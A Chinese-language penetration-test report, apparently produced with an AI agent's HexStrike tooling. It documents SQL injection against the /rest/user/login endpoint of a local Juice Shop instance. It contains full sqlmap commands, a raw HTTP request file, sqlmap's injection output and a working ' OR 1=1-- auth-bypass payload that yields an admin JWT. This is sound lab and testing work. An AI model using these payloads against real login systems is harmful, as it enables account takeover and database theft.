# SQL Injection 測試報告：`/rest/user/login`

- **測試日期**：2026-11-29
- **目標**：`http://localhost:3000/rest/user/login`
- **方法**：POST，`Content-Type: application/json`，注入點為 `email` 欄位
- **工具**：HexStrike（sqlmap 1.10.4#stable、execute_command、create_file）

---

## 1. 使用的工具與實際參數

### 1.1 初始嘗試：`tools.hexstrike.sqlmap_scan`

```json
{
  "url": "http://localhost:3000/rest/user/login",
  "data": "{\"email\":\"*\",\"password\":\"test\"}",
  "additional_args": "-p email --headers=\"Content-Type: application/json\" --batch --flush-session --level=5 --risk=3 --technique=BEUST"
}
```

結果**不可用**：sqlmap 將整個 body 視為 `(custom) POST parameter '#1*'`，注入 payload 破壞 JSON 字串，造成 8345 次 HTTP 500，最終誤判為 `not injectable`。

後續改為不帶 `*` marker 並搭配 `-p email`，則出現：

```text
[CRITICAL] all testable parameters you provided are not present within the given request data
[CRITICAL] no parameter(s) found for testing in the provided data
```

代表 `sqlmap_scan` wrapper 未正確將 JSON body 交給 sqlmap 解析，因此改用原始 HTTP 請求檔。

### 1.2 建立原始請求檔：`tools.hexstrike.create_file`

建立 `/tmp/opencode_sqli_req.txt`：

```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Content-Length: 42
Accept: */*

{"email":"test@example.com","password":"test"}
```

### 1.3 正式掃描：`tools.hexstrike.execute_command`

```bash
sqlmap -r /tmp/opencode_sqli_req.txt -p email \
  --batch --flush-session --ignore-code=401 \
  --level=5 --risk=3 --technique=BEUST
```

> `--ignore-code=401` 是必要的：基準請求（錯誤帳密）回傳 401，若不忽略，sqlmap 會直接判定 `not authorized` 而停止。

### 1.4 Auth bypass 驗證：`tools.hexstrike.execute_command`

```bash
curl -sS -i -X POST 'http://localhost:3000/rest/user/login' \
  -H 'Content-Type: application/json' \
  --data '{"email":"'"'"' OR 1=1--","password":"test"}'
```

---

## 2. sqlmap 判定結果

sqlmap 正確解析出 `JSON data found in POST body`，並辨識出注入點：

```text
sqlmap identified the following injection point(s) with a total of 575 HTTP(s) requests:
---
Parameter: JSON email ((custom) POST)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (NOT)
    Payload: {"email":"test@example.com' OR NOT 8525=8525-- Tbyo","password":"test"}
---
back-end DBMS: SQLite
```

關鍵日誌：

```text
[07:10:40] [INFO] (custom) POST parameter 'JSON email' appears to be
           'OR boolean-based blind - WHERE or HAVING clause (NOT)' injectable (with --code=401)
[07:14:49] [INFO] checking if the injection point on (custom) POST parameter 'JSON email' is a false positive
[07:14:49] (custom) POST parameter 'JSON email' is vulnerable
[07:14:50] [INFO] the back-end DBMS is SQLite
```

另偵測到 `target URL appears to have 13 columns in query`、`UNION injectable with 13 columns`，但最終確認的注入類型為 **boolean-based blind**。

**結論 (1)：存在 SQL Injection。** `email` 欄位可注入，後端 DBMS 為 SQLite，且已通過 sqlmap 的 false positive 檢查。

---

## 3. 是否可繞過登入驗證（Auth Bypass）

### 基準請求

```json
{"email":"test@example.com","password":"test"}
```

```http
HTTP/1.1 401 Unauthorized
Invalid email or password.
```

### 注入請求

```json
{"email":"' OR 1=1--","password":"test"}
```

```http
HTTP/1.1 200 OK
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...."}}
```

JWT 解碼後可見登入身分為 `admin@juice-sh.op`、`role: admin`（JWT 全文已省略）。

補充：sqlmap 回報的 payload 使用 `NOT 8525=8525`（條件為假，用於布林盲注判定），單獨發送時回 401，符合預期；改為 `OR 1=1` 後即成功登入並取得 admin JWT。

**結論 (2)：可以繞過登入驗證**，且取得 admin 角色 token。

---

## 4. 備註

- 第一次 `sqlmap_scan` 的 `not injectable` 是 **false negative**，原因是 `*` marker 模式破壞 JSON 造成大量 500，不能作為判定依據。
- 有效做法是使用 `-r` 原始 HTTP 請求檔，讓 sqlmap 以 `JSON email` 參數解析並注入。
- 所有測試皆在本機 `localhost:3000` 進行；暫存請求檔與回應檔已清除。
- sqlmap fetched data 紀錄位於 `~/.local/share/sqlmap/output/localhost`。
